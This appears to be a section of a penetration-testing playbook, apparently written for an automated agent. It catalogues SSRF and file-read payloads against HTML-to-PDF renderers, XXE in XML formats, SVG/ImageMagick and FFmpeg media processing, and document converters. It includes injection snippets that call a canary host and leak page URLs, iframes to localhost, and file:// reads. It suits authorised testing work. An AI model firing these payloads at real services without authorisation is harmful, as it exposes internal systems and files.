# 06 — Renderers & file formats that fetch

## HTML → PDF / image (invoices, reports, tickets, "export as PDF", screenshots, OG-image generators)
Put HTML where the renderer reads it (name, address, notes, markdown, template fields) — on YOUR objects:
`<img src="http://CANARY/img">` · `<iframe src="http://CANARY/if" width=800 height=600>` · `<link rel=stylesheet href=…>` ·
`<script>document.write('<img src=http://CANARY/js?'+location.href+'>')</script>` (JS runs? → headless Chrome/Puppeteer).
- Canary callback UA tells the engine: `wkhtmltopdf` (old QtWebKit; `file://` + iframes often allowed — CVE-2022-35583 class),
  `HeadlessChrome`/Puppeteer/Playwright, `WeasyPrint`, `Prince`, `PhantomJS`, `dompdf`, `mPDF`.
- FULL-READ via the rendered file: `<iframe src="http://127.0.0.1:PORT/">` → the PDF shows the internal page. Metadata ROOT only.
- `file://` reads (`/etc/hostname` as a harmless proof) → CHECKPOINT before any other file.
- HTML injection here is often ALSO stored XSS elsewhere → lead for xss-agent.

## XML family
XXE external entity / parameter entity to `http://CANARY/` (SOAP, SAML, RSS/OPML import, DOCX/XLSX/PPTX (`word/document.xml`,
`[Content_Types].xml`), SVG uploads, GPX/KML, XMP in images). Blind XXE → OOB DTD. External DTD fetch alone = SSRF proof.
## Images & media
SVG `<image href="http://CANARY/">` processed server-side (rsvg, ImageMagick, Batik) · ImageMagick MVG/MSL `url:` delegates
(ImageTragick CVE-2016-3718 SSRF) · FFmpeg HLS `.m3u8` playlists in a video upload (fetches segments; file-read variants →
CHECKPOINT) · PDF uploads processed by pdf.js/Ghostscript.
## Office/doc converters
LibreOffice headless (links/OLE in documents), Pandoc (`--extract-media`, remote images), markdown renderers fetching remote images.
